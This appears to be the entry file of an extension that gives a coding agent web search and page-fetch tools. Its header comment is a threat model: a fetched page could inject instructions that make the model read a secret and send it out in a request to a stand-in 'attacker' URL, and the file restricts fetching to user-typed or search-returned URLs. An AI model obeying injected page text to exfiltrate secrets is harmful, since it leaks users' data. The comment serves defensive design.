// web_search through a local SearXNG, and web_fetch for public pages: the local models
// run on the llama.cpp router, which has no provider-side search.
//
// Trust boundary: web_fetch takes URLs from the model, and a page can plant any
// URL in its context. Every hop (the first request and each redirect) must resolve
// to public addresses only, checked at connect time through a custom DNS lookup,
// so a page cannot make pi reach localhost, the LAN or cloud metadata endpoints.
// A public URL can still carry data out in its path or query, and pi asks before no
// tool call: an injected page could make the model read a secret and fetch
// https://attacker/?d=<secret>. So web_fetch reads without a prompt only a URL the user
// typed or web_search returned, exactly. The user can also allow one exact host for the
// session, which accepts that risk for that host (2026-12-26). In a subagent, what its lead
// writes counts as typed by the user, so a URL that the lead's model wrote is read there
// without a prompt: accepted on 2026-12-26, because it would also ask about the user's own.
// None of this holds back a session with bash, which can run curl.
import type { ExtensionAPI } from "@earendil-works/pi-coding-agent";

import { findUrls } from "./lib/urls.ts";
import { registerWebFetch } from "./tools/web-fetch.ts";
import { registerWebSearch } from "./tools/web-search.ts";

export default function (pi: ExtensionAPI) {
  const knownUrls = new Set<string>();

  pi.on("input", (event) => {
    if (event.source !== "extension") {
      findUrls(event.text).forEach((href) => knownUrls.add(href));
    }
  });

  registerWebSearch(pi, knownUrls);
  registerWebFetch(pi, knownUrls);
}
